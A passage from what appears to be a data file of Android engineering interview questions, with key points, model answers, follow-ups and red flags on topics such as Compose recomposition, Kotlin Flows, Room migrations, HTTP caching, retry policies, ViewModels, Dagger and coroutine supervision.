    keyPoints: `- **What triggers recomposition**: a write to snapshot state (\`mutableStateOf\`, \`derivedStateOf\` result, a \`collectAsStateWithLifecycle\` value) that a recompose scope read during composition, or a caller recomposing and passing arguments that are not equal/identical to last time.
- **Reproduce on a release-like build**: debug Compose is markedly slower (no R8, extra checks, no Baseline Profile), so judge jank on a minified, non-debuggable build on a low-end device.
- **Step 1 — confirm it is composition**: a system trace (Perfetto / Android Studio CPU profiler) shows whether long frames are spent in composition, layout, draw or off the UI thread entirely. Add the \`runtime-tracing\` artifact for composition tracing so composable names appear as trace sections.
- **Step 2 — find the hot scopes**: Layout Inspector's recomposition and skip counts show which nodes recompose per scroll tick; a row whose count climbs every frame is the target.
- **Step 3 — explain it**: Compose compiler reports (\`reportsDestination\`/\`metricsDestination\`) show which functions are skippable and which parameter types were inferred unstable.
- **Step 4 — fix the widest scope first**: move the state read lower or into a layout/draw lambda, add \`derivedStateOf\` for coarse results, add lazy-list \`key\`/\`contentType\`, then fix stability of the specific hot types (techniques: tech-120).
- **Step 5 — prove it**: a Macrobenchmark with \`FrameTimingMetric\` over the same scroll, before and after, and JankStats / Vitals slow-frame rates in the field. A lower recomposition count that does not move frame times was not the problem.`,
    answer: `- Confirm with a trace that the slow frames are composition, then use Layout Inspector counts to find the scopes that recompose every frame
- Use compiler reports to explain why (unstable params, wide state reads), and fix the widest scope first
- Prove it on a release build with a Macrobenchmark \`FrameTimingMetric\` before/after, not by feel`,
    followUp: `**Follow-up:** Deferred state reads — why do they help?
> Reading state inside a lambda narrows the recomposition scope to that block, and reading it inside a layout or draw lambda skips composition entirely — only that phase re-runs.

**Follow-up:** Layout Inspector shows a composable recomposing but frame times are fine. Do you fix it?
> Not urgently. Recomposition that is cheap and skips its children costs little; spend effort where the trace shows frame-time impact.

**Asked as: Diagnosis workflow: a Compose screen janks while scrolling — how do you find which composables over-recompose, and prove the fix?**`,
    redFlags: `- Sprinkles \`remember\`/\`@Stable\` on every parameter by reflex instead of measuring which composables actually over-recompose
- Profiles a debug build and "fixes" jank that does not exist in release
- Debugs jank with logging instead of tooling`,
  },
  {
    id: 'tech-140',
    type: 'technical',
    num: 140,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: 'Cold vs hot Flows: what do `stateIn` and `shareIn` solve?',
    tags: [ 'walmart', 'flow', 'coroutines', 'kotlin', 'palo-alto', 'sharingstarted' ],
    related: [ 'tech-15', 'tech-136', 'tech-209' ],
    keyPoints: `- Cold: each collector re-runs the builder (flow { }, Retrofit-generated flows) — one upstream per collector
- Hot: shared upstream, multi-cast (StateFlow, SharedFlow)
- stateIn/ShareIn convert cold → hot: upstream runs once while shared; WhileSubscribed stops it with no collectors
- Eagerly vs Lazily vs WhileSubscribed(5000): startup preheat vs first-collector vs rotation-tolerant lazy
- replay + extraBufferCapacity trade late-collector completeness against memory and back-pressure
`,
    answer: `- Cold: every collector starts its own builder run, so \`flow { }\` and Retrofit work repeat per subscriber
- \`stateIn\`/\`shareIn\` make it hot so one upstream run is multicast to all collectors
- \`Eagerly\` preheats, \`Lazily\` waits for the first collector, \`WhileSubscribed(5000)\` tolerates rotation`,
    followUp: `**Follow-up:** Why does \`stateIn\` demand an initial value while \`shareIn\` doesn't?
> \`stateIn\` produces a \`StateFlow\`, which must always hold a current value (and de-duplicates equal ones); \`shareIn\` produces a \`SharedFlow\` with configurable replay and no current value. Use \`shareIn\` for event streams or when no sensible initial state exists.

**Asked as: Cold vs hot Flows — what do stateIn/ShareIn actually solve, and what are the SharingStarted trade-offs?**`,
    redFlags: `- Thinks StateFlow is cold
- Uses Eagerly everywhere and never stops upstream`,
  },
  {
    id: 'tech-142',
    type: 'technical',
    num: 142,
    difficulty: 'M',
    star: false,
    section: 'Networking & Data',
    title: 'How do you ship a Room schema migration safely?',
    tags: [ 'walmart', 'room', 'database', 'testing', 'palo-alto', 'migration' ],
    related: [ 'tech-19', 'tech-72', 'sd-18' ],
    keyPoints: `- Versioned migrations with Migration objects; @AutoMigration for simple adds/renames with exportSchema=true
- Manual SQL for data transforms; test with MigrationTestHelper against exported schemas in CI
- Destructive fallback acceptable only for caches, never user data (cart, drafts)
- Ship a migration in a release BEFORE any destructive change lands
`,
    answer: `- Bump versions with \`Migration\` objects; \`@AutoMigration\` covers simple adds when \`exportSchema\` is true
- Validate each path in CI with \`MigrationTestHelper\` against the exported schema JSON
- Destructive fallback is acceptable for caches only; land the migration a release before any wipe`,
    followUp: `**Follow-up:** Why is exportSchema=true non-negotiable for production Room?
> Auto-migrations and migration tests both derive from the exported schema history`,
    redFlags: `- fallbackToDestructiveMigration on user-data DBs
- No migration tests`,
  },
  {
    id: 'tech-143',
    type: 'technical',
    num: 143,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'How would you build a country-list take-home app?',
    tags: [ 'walmart', 'take-home', 'recyclerview', 'architecture', 'interview-prep', 'countryviewer' ],
    related: [ 'tech-23', 'tech-60', 'tech-157' ],
    keyPoints: `- This is a real Walmart Android assignment (2022): fetch a country list (name, region, code, capital) → render in a RecyclerView in JSON order → robust error/edge-case handling → survive rotation AND background activity destruction. Graded on code quality of what you choose to build, not feature count
- Architecture: ViewModel + StateFlow UiState (Loading/Success/Error), Repository over Retrofit, list in a Fragment or Compose
- Rotation: state in ViewModel; process death via SavedStateHandle or an explicit refetch policy
- Errors: typed UiState.Error with retry; empty state; malformed items tolerated (skip or placeholder — never crash)
`,
    answer: `- Optimize for reviewable quality over feature count — a small, clean, tested slice beats a sprawling one
- Make every state explicit (loading, content, empty, error-with-retry) and prove it survives rotation and process death
- Call out your trade-offs in the README; graders read the reasoning as closely as the code`,
    followUp: `**Follow-up:** The list were 100K items — what changes?
> Paging 3 with a Room-backed boundary callback, DiffUtil recycling, image prefetch windows

**Asked as: Walk through how you would build Walmart's CountryViewer take-home: fetch JSON, render a RecyclerView list, survive rotation, handle errors.**`,
    redFlags: `- Loads JSON on the main thread or in onCreate without lifecycle handling
- No error or empty states
- State lost on rotation`,
  },
  {
    id: 'tech-144',
    type: 'technical',
    num: 144,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'What does a sane Android test pyramid look like, and which tools belong at each layer?',
    tags: [ 'walmart', 'testing', 'quality', 'truecaller' ],
    related: [ 'tech-25', 'tech-65', 'tech-116', 'tech-61' ],
    keyPoints: `- Unit (JVM: JUnit, Turbine for flows, coroutines runTest): ViewModels, use cases, mappers — fast, in the thousands
- Integration: Room in-memory, MockWebServer, Hilt test components
- UI: Compose testing APIs or Espresso — few, journey-level; screenshot tests (Paparazzi/Roborazzi) for visual regression
- Which test double to use at each boundary is its own question (fakes vs mocks: tech-61)
`,
    answer: `- Push each check down to the cheapest layer that can catch the bug; most should never need a device
- Spend device time only on journeys that cross real framework boundaries
- Treat a slow or flaky suite as a pyramid-shape problem, not a CI-hardware problem`,
    followUp: `**Follow-up:** Why inject dispatchers instead of hard-coding Dispatchers.IO?
> Testability — swap to a StandardTestDispatcher under runTest; also enables per-module threading guarantees`,
    redFlags: `- Inverted pyramid (mostly instrumentation tests)
- Tests ViewModels on an emulator when a JVM test with \`runTest\` would do`,
  },
  {
    id: 'tech-146',
    type: 'technical',
    num: 146,
    difficulty: 'H',
    star: false,
    section: 'Performance & Security',
    title: 'Cold start is 3s and the target is under 1s — what do you actually do?',
    tags: [ 'walmart', 'performance', 'startup', 'baseline-profiles' ],
    related: [ 'tech-34', 'tech-98', 'tech-114' ],
    keyPoints: `- Measure first: Perfetto/macrobenchmark traces to see startup phases (Application.onCreate, activity inflate, first frame)
- Baseline Profiles: precompile hot paths (first-frame render, critical parsing) — usually the single biggest win
- App Startup library to sequence lazy initializers; move non-critical SDK init off the critical path (async or post-first-frame)
- Cut work: trim the startup DI graph, defer analytics, R8 full mode, no blocking disk/network in onCreate
- Guard: startup benchmarks in CI to prevent regressions
`,
    answer: `- Spend the first day measuring — a phase-by-phase trace tells you which of the three seconds to attack first
- Take the big structural wins first (Baseline Profile, deferred SDK init), then trim the remainder
- Lock the result in with a CI benchmark, or the 3s comes back within a quarter`,
    followUp: `**Follow-up:** The lab benchmark now says 900ms — how do you know real users see it?
> Watch field data: Android Vitals startup metrics and an app-start trace (e.g. Firebase Performance) ending at \`reportFullyDrawn()\`, segmented by device tier. Lab macrobenchmarks guard against regressions; P50/P90 on low-end devices is the real target.`,
    redFlags: `- Random micro-optimizations with no trace evidence
- Ships startup work in Application.onCreate without measuring`,
  },
  {
    id: 'tech-147',
    type: 'technical',
    num: 147,
    difficulty: 'M',
    star: false,
    section: 'Performance & Security',
    title: 'Memory grows on every rotation until the app ANRs. How do you find the leak?',
    tags: [ 'walmart', 'memory-leak', 'performance', 'lifecycle' ],
    related: [ 'tech-164', 'tech-62', 'tech-114' ],
    keyPoints: `- Reproduce and capture a heap dump; LeakCanary on debug builds auto-dumps and shows the reference chain
- Usual suspects: listeners/callbacks registered on the Activity, non-static inner Handler/AsyncTask, coroutine scope tied to the Activity, static View/Context refs, undisposed Rx subscriptions
- Fix pattern: lifecycle-aware registration (viewLifecycleOwner in fragments), scope work to viewModelScope, static inner classes + WeakReference where a Handler is required
- ANR link: leaked Activity keeps work alive; after fixing the leak, profile remaining jank separately
`,
    answer: `- Prove the leak before fixing it: rotate repeatedly, then read the reference chain from a heap dump
- Fix the owner, not the symptom — tie each registration and coroutine to the lifecycle that should end it
- Re-measure after the fix; remaining ANR time is a separate jank problem`,
    followUp: `**Follow-up:** Fragment listener registered in onViewCreated vs onAttach — which owner?
> viewLifecycleOwner for view-scoped work; onAttach-time registration uses the fragment lifecycle and cleans up in onDestroy

**Asked as: A screen shows memory growth on every rotation until it ANRs — how do you find and fix the leak?**`,
    redFlags: `- Fixes symptoms with restart hacks
- Calls \`System.gc()\` or bumps \`largeHeap\` to hide the growth`,
  },
  {
    id: 'tech-148',
    type: 'technical',
    num: 148,
    difficulty: 'E',
    star: false,
    section: 'Networking & Data',
    title: 'How does HTTP caching work on Android, and when do conditional requests (`ETag` / `If-None-Match`) help?',
    tags: [ 'networking', 'http', 'caching', 'okhttp' ],
    related: [ 'tech-18', 'tech-96', 'tech-97' ],
    keyPoints: `- Two mechanisms: **freshness** (\`Cache-Control: max-age=300\`) reuses a stored response with zero network; **revalidation** (\`ETag\`) asks the server whether the stale copy is still valid
- Client sends \`If-None-Match: "<etag>"\`; a \`304 Not Modified\` carries no body — it saves bandwidth, not the round trip
- OkHttp caches transparently once configured: \`OkHttpClient.Builder().cache(Cache(dir, 10L * 1024 * 1024))\` — storing, honoring \`Cache-Control\`, and sending conditional GETs automatically
- Offline reads: \`CacheControl.FORCE_CACHE\` serves the stored copy even when expired; \`FORCE_NETWORK\` skips the cache to refresh
- Strong vs weak validators: \`ETag\` catches same-second edits; \`Last-Modified\`/\`If-Modified-Since\` is the 1-second-granularity fallback
- Only GET/HEAD are cacheable; a response fetched with an \`Authorization\` header is stored only when cache directives explicitly allow it
- \`private\` responses stay client-side only; missing \`Vary\` handling breaks gzipped or content-negotiated payloads
- Auth-heavy product APIs often want \`no-store\` here and a Room cache instead — the HTTP cache is for idempotent reads, not offline-first writes`,
    answer: `- \`Cache-Control\` freshness reuses a stored response without network; \`ETag\`/\`If-None-Match\` revalidation answers \`304\` with no body
- OkHttp does both automatically once you set \`Builder().cache(Cache(dir, size))\`; \`FORCE_CACHE\` covers offline reads
- 304 saves bytes, not round trips — real offline-first data belongs in Room, not just the HTTP cache`,
    followUp: `**Follow-up:** The endpoint sends no \`ETag\` — what else can you use?
> \`Last-Modified\` with \`If-Modified-Since\` is the weaker fallback; \`stale-while-revalidate\` (supported by many CDNs) renders the cached copy and refreshes in the background`,
    redFlags: `- Claims a 304 saves latency — it is still a full round trip; only the body is saved
- Conflates freshness with revalidation, or hand-rolls a response cache when OkHttp's disk cache would do
- Caches authenticated writes and calls that offline-first`,
  },
  {
    id: 'tech-149',
    type: 'technical',
    num: 149,
    difficulty: 'M',
    star: true,
    section: 'Networking & Data',
    title: 'How do you retry failed requests on a flaky mobile network without double-submitting an order?',
    tags: [ 'networking', 'okhttp', 'resilience', 'coroutines', 'truecaller' ],
    related: [ 'tech-18', 'tech-20' ],
    keyPoints: `- Classify failures first: transient (\`SocketTimeoutException\`, \`ConnectException\`, 408/429/502/503) is retryable; terminal (400/403/404) is not, and 401 belongs to the token-refresh path, not the retry loop
- Exponential backoff with jitter — 1s, 2s, 4s plus a random offset so the whole fleet does not stampede the recovering server; honor \`Retry-After\` on 429/503
- OkHttp \`retryOnConnectionFailure(true)\` only covers connection-level fallback (route failover, stale pooled connections) — it never retries a 500 response
- Put the policy in exactly one layer; repository-side example:
\`\`\`kotlin
.retryWhen { cause, attempt ->
  if (attempt >= 3 || !cause.isTransient()) return@retryWhen false
  delay((1L shl attempt.toInt()) * 1_000 + Random.nextLong(500))
  true
}
\`\`\`
- Idempotency: GET/PUT/DELETE are idempotent by contract; retrying a POST that creates an order risks a double charge — send a client-generated idempotency-key header the server dedupes
- Keep the loop cancellable (\`viewModelScope\`; stop when the user leaves the screen) and add a retry budget so one broken endpoint cannot flood retries
- Retries that must survive process death are durable work, not in-memory loops: WorkManager with a \`NetworkConstraint\` and \`BackoffCriteria(EXPONENTIAL, 30s)\``,
    answer: `- Retry only transient failures with exponential backoff + jitter, honor \`Retry-After\`, cap attempts — 401 goes to refresh, 4xx stay terminal
- OkHttp connection retry is not HTTP-status retry: keep one policy layer, typically a repository \`retryWhen\`
- Non-idempotent POSTs need an idempotency key; retries that must outlive the process belong in WorkManager`,
    redFlags: `- Retries POSTs without an idempotency key, risking double orders or double charges
- Fixed-interval or unbounded retry storms; two layers (interceptor + repository) both retrying the same call`,
  },
  {
    id: 'tech-150',
    type: 'technical',
    num: 150,
    difficulty: 'H',
    star: false,
    section: 'Networking & Data',
    title: 'How do you keep the app from crashing when the backend JSON changes?',
    tags: [ 'networking', 'serialization', 'retrofit', 'api', 'truecaller' ],
    related: [ 'tech-18', 'tech-100', 'tech-142' ],
    keyPoints: `- Assume old APKs live forever: a client shipped six months ago cannot be force-updated, so parsing must be a tolerant reader
- Unknown fields: kotlinx \`Json { ignoreUnknownKeys = true }\`; Gson and Moshi ignore them by default; Jackson needs \`FAIL_ON_UNKNOWN_PROPERTIES\` off or \`@JsonIgnoreProperties(ignoreUnknown = true)\`
- The real crasher is enums and sealed discriminators: a new server value throws \`JsonDataException\`/\`UnknownValueException\` — fix with kotlinx \`coerceInputValues = true\` (default on unknown enum), Moshi 1.13+ fallback enum adapters, or an \`UNKNOWN\` branch in the sealed hierarchy
- Kotlin nullability is the enforcement point: new fields enter as nullable-with-default; tightening later is safe, relaxing a non-null field is a breaking change for clients that trusted it
- Backend rules: additive changes only — renames, type changes, and removals are breaking; dual-write plus a deprecation window, negotiated via \`Accept-Version\` / \`X-Client-Version\` headers
- Ship order: tolerant client first, server flips after; a Crashlytics breadcrumb around deserialization turns a bad contract change into a monitored alert instead of a mystery crash wave
- When a breaking change is unavoidable, version the path (\`/v2\`) and run v1 + v2 side by side until telemetry shows old-client traffic decays below the sunset threshold
- Lock the contract: OpenAPI/proto-generated models plus CI compatibility tests (current schema vs the last N shipped client versions) — hand-written DTOs drift silently`,
    answer: `- Turn on tolerant parsing (\`ignoreUnknownKeys\`) and give enums/sealed discriminators a fallback branch — unknown values must never crash an old client
- Field additions are safe; renames, type changes, removals are breaking: deprecation windows, version headers, tolerant client ships first
- Enforce the contract with generated models and CI schema-compat tests, and alert on deserialization errors like crashes`,
    followUp: `**Follow-up:** How do you roll API changes out safely while the backend keeps evolving its JSON?

**Asked as: The backend keeps evolving its JSON — how do you keep the Android client from crashing on new fields, and roll API changes out safely?**`,
    redFlags: `- Every DTO field non-nullable with no default — one new server enum value crashes old clients
- Believes client and server deploy together, or that \`ignoreUnknownKeys\` alone also covers enum and discriminator breaks`,
  },
  {
    id: 'tech-151',
    type: 'technical',
    num: 151,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'Single-activity vs multi-activity: how would you architect navigation for a large app?',
    tags: [ 'architecture', 'navigation', 'activity', 'compose' ],
    related: [ 'tech-28', 'tech-71', 'tech-6' ],
    keyPoints: `- Google app-architecture default: one thin host \`Activity\` + Navigation Component (Views) or Compose \`NavHost\`; destinations are Fragments/Composables and the back stack is explicit \`NavBackStackEntry\` data
- Deep links declared per destination (\`<deep-link>\` / \`navDeepLink\`) build the parent stack automatically — Up and history behave without launcher activities per screen
- What single-activity buys: one window story (insets, IME, \`OnBackPressedDispatcher\`/predictive back), custom transitions, shared \`ViewModelStoreOwner\` boundaries, no activity relaunch per hop
- What multi-activity still buys: OS-managed memory relief (back-stack activities destroyed under pressure and restored via \`onSaveInstanceState\` for free), true task/\`launchMode\`/\`taskAffinity\`/PiP semantics, hard isolation for system-integrated features (custom tabs, camera, assistant)
- Single-activity risks: the host turns into a god object if nav plumbing is not extracted; every screen shares one crash/process window; the deep-link matrix needs explicit tests
- Multi-module apps wire features through navigation contracts / route strings instead of direct destination-class imports — that is what lets feature modules compile independently (tech-102)
- Legacy external contracts (other apps starting \`PaymentActivity\`) survive a migration: keep those activities as thin adapters that navigate into the graph
- Compose reality: single-activity is near-universal (\`setContent\` + \`NavHost\`); cross-screen results move from \`startActivityForResult\` to shared state or \`rememberLauncherForActivityResult\``,
    answer: `- Default to one thin host \`Activity\` + Navigation/\`NavHost\`: explicit back stack, declarative deep links, unified insets and predictive-back handling
- Multi-activity wins where the OS helps: free memory-pressure restore, task/PiP semantics, hard isolation for camera or custom-tab features
- Keep the host logic-free; cross-module navigation goes through contracts, never direct destination imports`,
    followUp: `**Follow-up:** How do deep links land mid-graph with Up still working?
> The nav graph declares the parent hierarchy; the framework builds the missing back stack entries on the way to the deep destination`,
    redFlags: `- Sprinkles \`startActivity\` calls between feature screens with no graph or back-stack story
- Picks multi-activity "because that is how it started" and cannot name what single-activity gives up`,
  },
  {
    id: 'tech-153',
    type: 'technical',
    num: 153,
    difficulty: 'E',
    star: false,
    section: 'Concurrency',
    title: 'What is the main thread, and why must UI work stay on it?',
    tags: [ 'concurrency', 'main-thread', 'ui', 'basics', 'truecaller' ],
    related: [ 'tech-15', 'tech-88', 'tech-9' ],
    keyPoints: `- Every Android app starts one main thread running a \`Looper\` + \`MessageQueue\`: input events, drawing callbacks, and \`Activity\`/\`Fragment\` lifecycle callbacks all execute as messages on it
- The widget toolkit is not thread-safe: \`View\` mutation is allowed only from the thread that created the hierarchy; violating it throws \`CalledFromWrongThreadException\` from \`ViewRootImpl.checkThread()\`
- The single-threaded flip side: lifecycle and \`onClick\` code needs no locking — but anything blocking the thread stalls input and drawing, and ANRs fire at 5s input / 10s broadcast (tech-9)
- Frame budgets are spent here too: vsync/\`Choreographer\` callbacks run on main, so measure/layout/draw must fit in ~16ms at 60Hz (tech-54)
- Pattern: run work off-main (\`withContext(Dispatchers.IO)\`), post results back (\`withContext(Dispatchers.Main)\`); \`viewModelScope\` and \`lifecycleScope\` already default to Main (tech-15)
- Only one main thread per process — background threads never own it; post to it, do not touch its views directly
- Legacy idioms still in codebases: \`runOnUiThread\`, \`Handler(Looper.getMainLooper()).post\`, \`View.post\` (tech-88)
- Debug guard: \`StrictMode\` thread policy in debug builds flags accidental main-thread disk/network before users do`,
    answer: `- The main thread runs a \`Looper\`/\`MessageQueue\` executing input, drawing, and lifecycle callbacks
- \`View\` APIs are not thread-safe — off-thread mutation throws; blocking main past the timeout shows the ANR dialog
- Work belongs on \`Dispatchers.IO\`, results posted back with \`withContext(Dispatchers.Main)\``,
    redFlags: `- Says updating a \`TextView\` from a background thread "usually works fine"
- Cannot connect main-thread blocking to the ANR dialog`,
  },
  {
    id: 'tech-154',
    type: 'technical',
    num: 154,
    difficulty: 'E',
    star: false,
    section: 'Concurrency',
    title: 'What is a coroutine, and how is it different from a thread?',
    tags: [ 'concurrency', 'coroutines', 'basics', 'kotlin' ],
    related: [ 'tech-14', 'tech-16', 'tech-107' ],
    keyPoints: `- A thread is an OS scheduling unit with its own stack (hundreds of KB–MB reserved); blocking one idles the whole thread, and you sustain dozens
- A coroutine is a lightweight, cancellable task that runs *on* threads — thousands fit on a small pool because suspending returns control instead of blocking
- At a suspension point the continuation is stored and the thread is released for other work; resume happens later on whatever thread the dispatcher supplies (the CPS machinery is tech-107)
- \`Dispatchers.Main\`/\`IO\`/\`Default\` choose the backing threads; a coroutine owns none, so a \`suspend\` call never blocks its caller thread
- Structured concurrency: coroutines belong to a \`Job\` in a scope (\`viewModelScope\`) and cancel together with it; a raw \`Thread\` or \`GlobalScope.launch\` is an orphan someone must clean up manually (tech-17, tech-89)
- Failure model differs too: an uncaught exception on a raw thread kills it; in a scope the \`Job\` propagates failure per \`coroutineScope\`/\`supervisorScope\` rules (tech-158)
- RxJava comparison: coroutines replace single-use Observable chains with sequential-looking code plus lifecycle-bound cancellation (tech-78)
- Never block inside a coroutine (\`Thread.sleep\`, sync socket IO) — that puts the thread back; use suspending APIs, and keep \`runBlocking\` for \`main()\` bridges and tests`,
    answer: `- Threads are heavyweight OS resources; coroutines are lightweight tasks multiplexed over a dispatcher pool
- Suspending stores the continuation and releases the thread; the dispatcher decides where it resumes
- Scopes tie coroutines to a \`Job\`, so UI-bound work cancels with its owner instead of leaking`,
    redFlags: `- Says a coroutine "runs on its own thread" — it is scheduled on one
- Launches from \`GlobalScope\` or spawns raw threads in a ViewModel with no cancellation story`,
  },
  {
    id: 'tech-155',
    type: 'technical',
    num: 155,
    difficulty: 'E',
    star: false,
    section: 'Jetpack',
    title: 'What is a ViewModel and how does it survive a configuration change?',
    tags: [ 'jetpack', 'viewmodel', 'lifecycle', 'state', 'walmart' ],
    related: [ 'tech-6', 'tech-95', 'tech-138', 'tech-82', 'tech-120' ],
    keyPoints: `- Holds UI state and in-flight work so rotation does not refetch or reseed everything in \`onCreate\`
- Mechanism: \`ComponentActivity\` keeps a \`ViewModelStore\`; on a configuration change the Activity instance is destroyed, but the store is handed to the new instance — the ViewModel never lived inside the dying object, it lived in the retained store
- Scope equals lifetime: resolve from the right \`ViewModelStoreOwner\` — \`by viewModels()\` (this screen), \`by activityViewModels()\` (shared across fragments), \`by navGraphViewModels()\` (a nested back stack)
- Framework contract: never reference a \`View\` or \`Activity\` — the ViewModel outlives them, so it leaks the destroyed instance and can crash emitting into it after destroy; \`AndroidViewModel\` is the exception only for Application context, otherwise inject app-scoped dependencies
- One-shot UI events (navigate, show a snackbar) leave through a \`Channel\` or \`SharedFlow\` the UI collects — never through a callback the Activity registers on the ViewModel
- \`onCleared()\` fires when the owner truly finishes — cancel \`viewModelScope\` work, close listeners and cursors; that coupling is what makes coroutines leak-safe here (tech-89)
- State restoration pairs: the ViewModel keeps heavy objects across config change; \`SavedStateHandle\` keeps a small Bundle-serializable map across process death (tech-95) — nav args, query text, selection ids belong there; large lists do not (refetch them from DB/cache)
- Factory injection (Hilt \`@HiltViewModel\`) is how you get a repository into it without a Context
- Testability: with injected dependencies and no framework imports, a ViewModel is a plain JVM class — JUnit + Turbine, no device (tech-23)`,
    answer: `- Anything that must outlive a rotation — UI state, in-flight loads — lives in the ViewModel, never the Activity
- Choose the owner on purpose: it decides who shares the instance and when \`onCleared()\` runs
- Treat it as rotation insurance only; pair it with \`SavedStateHandle\` for process death`,
    followUp: `**Follow-up:** A Fragment is replaced and pushed onto the back stack — is its ViewModel cleared?
> No. Its view is destroyed, but the \`FragmentManager\` keeps the fragment's \`ViewModelStore\` while the entry is on the back stack; \`onCleared()\` runs only when the fragment is popped or removed for good. That is why collecting in \`viewLifecycleOwner\`, not the fragment, matters.`,
    redFlags: `- Stores an \`Activity\`, \`View\`, or fragment callback reference inside it
- Resolves a shared ViewModel with \`by viewModels()\` in two fragments and wonders why they don't see the same state`,
  },
  {
    id: 'tech-156',
    type: 'technical',
    num: 156,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'What are `Provides` and `Binds` in Dagger, and when do you use each?',
    tags: [ 'dagger', 'dependency-injection', 'notion' ],
    related: [ 'tech-25', 'tech-168' ],
    keyPoints: `- \`@Provides\` decorates a concrete method inside a \`@Module\` that manually builds and returns the dependency — you write the body
- \`@Binds\` decorates an abstract method with no body: it just tells Dagger which implementation satisfies an interface, and only works when that implementation already has an \`@Inject\` constructor
- \`Provides\` is required for anything you don't own or that needs construction logic — third-party SDK types, \`Retrofit\`/\`OkHttpClient\` builder chains, \`@Singleton\` instances assembled from several other bindings
- \`Binds\` is required to live in an abstract \`@Module\` (or a \`@Module interface\`), since abstract methods can't sit in a concrete class
- \`Binds\` generates less code: Dagger elides an extra factory and just points the interface binding at the existing constructor factory, which also compiles faster
- Mixing both in one module needs Kotlin's \`@Module\` composed of an abstract class/interface for \`Binds\` plus a companion object for \`Provides\`, since a single interface can't hold static provider methods`,
    answer: `- \`@Provides\`: concrete method that manually constructs and returns a dependency — for types you don't own or that need real construction logic
- \`@Binds\`: abstract method that maps an interface to an \`@Inject\`-constructed implementation, with no body
- Prefer \`Binds\` whenever it applies — smaller generated surface and faster compiles; fall back to \`Provides\` for anything requiring actual object-building code`,
    followUp: `**Follow-up:** Why is \`Binds\` preferred over \`Provides\` whenever both would work?
> Less generated code — no redundant factory — and it reads as a direct statement of intent ("this interface is satisfied by this impl"). Dagger's own style guide recommends \`Binds\` whenever the target type already has an \`@Inject\` constructor.`,
    redFlags: `- Uses \`@Provides\` to wire an interface to an impl that already has an \`@Inject\` constructor, unaware \`Binds\` exists for exactly that
- Tries to put logic inside a \`@Binds\` method — it must be abstract with no body; logic belongs in \`@Provides\``,
  },
  {
    id: 'tech-157',
    type: 'technical',
    num: 157,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'MVVM vs MVI — what\'s the architectural difference?',
    tags: [ 'architecture', 'mvvm', 'mvi', 'notion', 'walmart', 'state', 'palo-alto', 'truecaller' ],
    related: [ 'tech-151', 'tech-45', 'tech-46', 'tech-102', 'tech-132' ],
    keyPoints: `- MVVM: the View observes several independent streams exposed by the ViewModel — one \`StateFlow\`/\`LiveData\` per piece of state; the screen's overall state is implicit, assembled from N separate emissions
- MVI: the View observes a single immutable \`State\` object per screen; every user action is modeled as an \`Intent\`, run through a pure reducer, producing the next \`State\` — strictly unidirectional
- MVI makes the data flow explicit and enforceable in code (\`Intent -> Reducer -> State -> View\`); MVVM only conventionally encourages one-way binding, nothing stops a ViewModel method from mutating state ad hoc
- Consistency: MVI's single state object updates atomically, so a composable recomposition always sees a coherent snapshot; MVVM's scattered observables can update at different times within one frame (tearing)
- Debuggability: an MVI \`State\` is a plain data class you can log, diff, and replay for a bug report; MVVM state is reconstructed by hand from several sources
- Cost: MVI adds boilerplate — sealed \`Intent\`, sealed \`State\`, a reducer function — and can feel heavy for a simple screen with two fields
- Both are typically built on the same Kotlin/Compose primitives (\`StateFlow\`, \`collectAsStateWithLifecycle\`); MVI is best read as MVVM plus a stricter, consolidated state discipline, not a different stack
- **When MVI earns its complexity** (e.g. a large retail app like Walmart's):
  - State is highly interdependent — feed + cart badge + promo banner must never disagree
  - You need time-travel / replay debuggability from logged states
  - Many teams touch the same screens and need one enforced pattern
- **When MVVM wins**: simple screens, iteration speed matters, reducer boilerplate outweighs the control`,
    answer: `- Default to MVVM with a single \`UiState\` per screen; upgrade to full MVI only when the screen's state is interdependent
- Pay the reducer boilerplate where consistency and replayable state are worth more than velocity
- In interviews, frame MVI as a stricter discipline on the same primitives, not a rival framework`,
    followUp: `**Follow-up:** What is "tearing" and why does MVI avoid it?
> When independent state fields are published as separate emissions, a recomposition can render a frame mixing an updated field with a stale one. A single immutable state object updates in one atomic emission, so every recomposition sees a fully consistent snapshot.

**Follow-up:** How do you migrate a ViewModel-based screen to MVI incrementally?
> Collapse exposed streams into one UiState first (MVVM with single state), then introduce an intent/reducer layer on top — no big-bang rewrite.`,
    redFlags: `- Describes MVI as "MVVM with a different name" and can't name the reducer or the single-state contract
- Proposes mutating the state object in place instead of emitting a new one
- Presents MVI as strictly better and would impose it on a two-field settings screen`,
  },
  {
    id: 'tech-158',
    type: 'technical',
    num: 158,
    difficulty: 'H',
    star: true,
    section: 'Concurrency',
    title: '`supervisorScope` vs `coroutineScope`: when do you use each?',
    tags: [ 'coroutines', 'concurrency', 'supervisorscope', 'exceptions', 'walmart', 'notion', 'palo-alto', 'truecaller' ],
    related: [ 'tech-17', 'tech-77', 'tech-112', 'ds-46' ],
    keyPoints: `- Default structured concurrency uses a regular \`Job\`: any child's unhandled exception cancels its parent, and a cancelled parent cancels every other child — one failure takes the whole subtree down. \`coroutineScope { }\` is that **fail-fast** shape: right when the results are jointly required (load profile *and* permissions, or nothing).
- \`supervisorScope { ... }\` (or a coroutine with a \`SupervisorJob\`) breaks upward propagation: a child failing does not cancel the supervisor or its siblings, so each direct child fails independently — right when the parts are independent (price + stock + promo widgets).
- Cancellation still flows downward as normal — cancelling the supervisor itself, or its own parent, still cancels every child underneath it; supervision only changes which direction *failures* travel, not which direction *cancellation* travels
- Supervision only breaks propagation for **direct children** of the supervisor job — a failure inside a child's own nested \`coroutineScope\` still cancels that child's subtree normally before it surfaces
- Exceptions aren't swallowed for free: put handling where the exception surfaces. A \`launch\`ed child under a supervisor still needs a \`CoroutineExceptionHandler\` or its own try/catch (otherwise it reaches the thread's uncaught-exception handler and crashes the app); an \`async\` child's exception is deferred until \`.await()\` and must be caught there individually
- Never let error handling swallow cancellation: a \`catch (e: Exception)\` around suspending calls also catches \`CancellationException\` — rethrow it (or catch narrower types), or a cancelled coroutine keeps running
- \`viewModelScope\` and \`lifecycleScope\` are built on \`SupervisorJob() + Dispatchers.Main.immediate\`, so their **top-level** \`launch\`es are already independent; you still need \`supervisorScope\` for independent children *inside* one of those coroutines

\`\`\`kotlin
